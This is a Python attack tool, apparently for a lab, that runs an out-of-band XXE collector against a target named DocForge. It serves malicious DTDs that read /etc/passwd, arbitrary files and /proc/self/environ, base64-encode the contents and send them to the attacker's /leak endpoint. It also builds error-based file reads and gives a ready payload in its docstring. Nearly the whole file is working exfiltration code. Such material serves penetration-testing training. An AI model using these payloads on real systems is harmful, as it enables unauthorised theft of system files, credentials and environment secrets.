#!/usr/bin/env python3
"""
DocForge XXE — attacker collector.

A minimal out-of-band server for the lab. It serves the malicious DTDs the
target fetches, and logs/decodes the callbacks that carry exfiltrated data.
It is the self-hosted stand-in for interactsh on an isolated network.

Run it on a host the target container can reach, then point your payloads at it:

    python3 collector.py --host 192.168.1.50 --port 9095
    # (or --host host.docker.internal when the lab runs on the same machine)

Payload sent to DocForge:

    <?xml version="1.0"?>
    <!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://192.168.1.50:9095/dtd/passwd"> %dtd; ]>
    <r>x</r>

Endpoints:
    /dtd/passwd            OOB base64 exfil of /etc/passwd  -> /leak
    /dtd/read?file=PATH    OOB base64 exfil of any file     -> /leak
    /dtd/environ           error-based read of /proc/self/environ (base64)
    /dtd/flag?path=PATH    error-based read of a file (multi-line, direct)
    /leak?d=...            callback sink (decoded + printed)
"""
import argparse
import base64
import datetime
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HOST = "127.0.0.1"
PORT = 9095


def base_url():
    return f"http://{HOST}:{PORT}"


def ts():
    return datetime.datetime.now().strftime("%H:%M:%S")


class Handler(BaseHTTPRequestHandler):
    def _serve_dtd(self, body: str):
        b = body.encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/xml-dtd")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(u.query)

        if u.path == "/dtd/passwd":
            print(f"[{ts()}] target fetched /dtd/passwd  (OOB exfil armed)")
            self._serve_dtd(
                '<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">\n'
                f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'{base_url()}/leak?d=%file;\'>">\n'
                '%eval;\n%exfil;\n')

        elif u.path == "/dtd/read":
            f = q.get("file", ["/etc/passwd"])[0]
            print(f"[{ts()}] target fetched /dtd/read file={f}  (OOB exfil armed)")
            self._serve_dtd(
                f'<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource={f}">\n'
                f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'{base_url()}/leak?d=%file;\'>">\n'
                '%eval;\n%exfil;\n')

        elif u.path == "/dtd/environ":
            print(f"[{ts()}] target fetched /dtd/environ  (error-based, base64)")
            self._serve_dtd(
                '<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/proc/self/environ">\n'
                '<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM \'file:///nonexistent/%file;\'>">\n'
                '%eval;\n%err;\n')

        elif u.path == "/dtd/flag":
            path = q.get("path", ["/etc/hostname"])[0]
            print(f"[{ts()}] target fetched /dtd/flag path={path}  (error-based)")
            self._serve_dtd(
                f'<!ENTITY % file SYSTEM "file://{path}">\n'
                '<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM \'file:///nonexistent/%file;\'>">\n'
                '%eval;\n%err;\n')

        elif u.path == "/leak":
            d = q.get("d", [""])[0]
            print(f"[{ts()}] >>> OOB CALLBACK  ({len(d)} b64 chars)")
            try:
                decoded = base64.b64decode(d).decode("utf-8", "replace")
                print("----- exfiltrated data -----")
                print(decoded)
                print("----------------------------")
            except Exception as e:
                print("   (could not base64-decode:", e, ") raw:", d[:120])
            self.send_response(200)
            self.end_headers()

        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1",
                    help="address the TARGET can reach you on (goes into the DTD URLs)")
    ap.add_argument("--port", type=int, default=9095)
    args = ap.parse_args()
    HOST, PORT = args.host, args.port
    print(f"DocForge XXE collector listening on 0.0.0.0:{PORT}")
    print(f"Payload DTD base URL: {base_url()}/dtd/...")
    ThreadingHTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
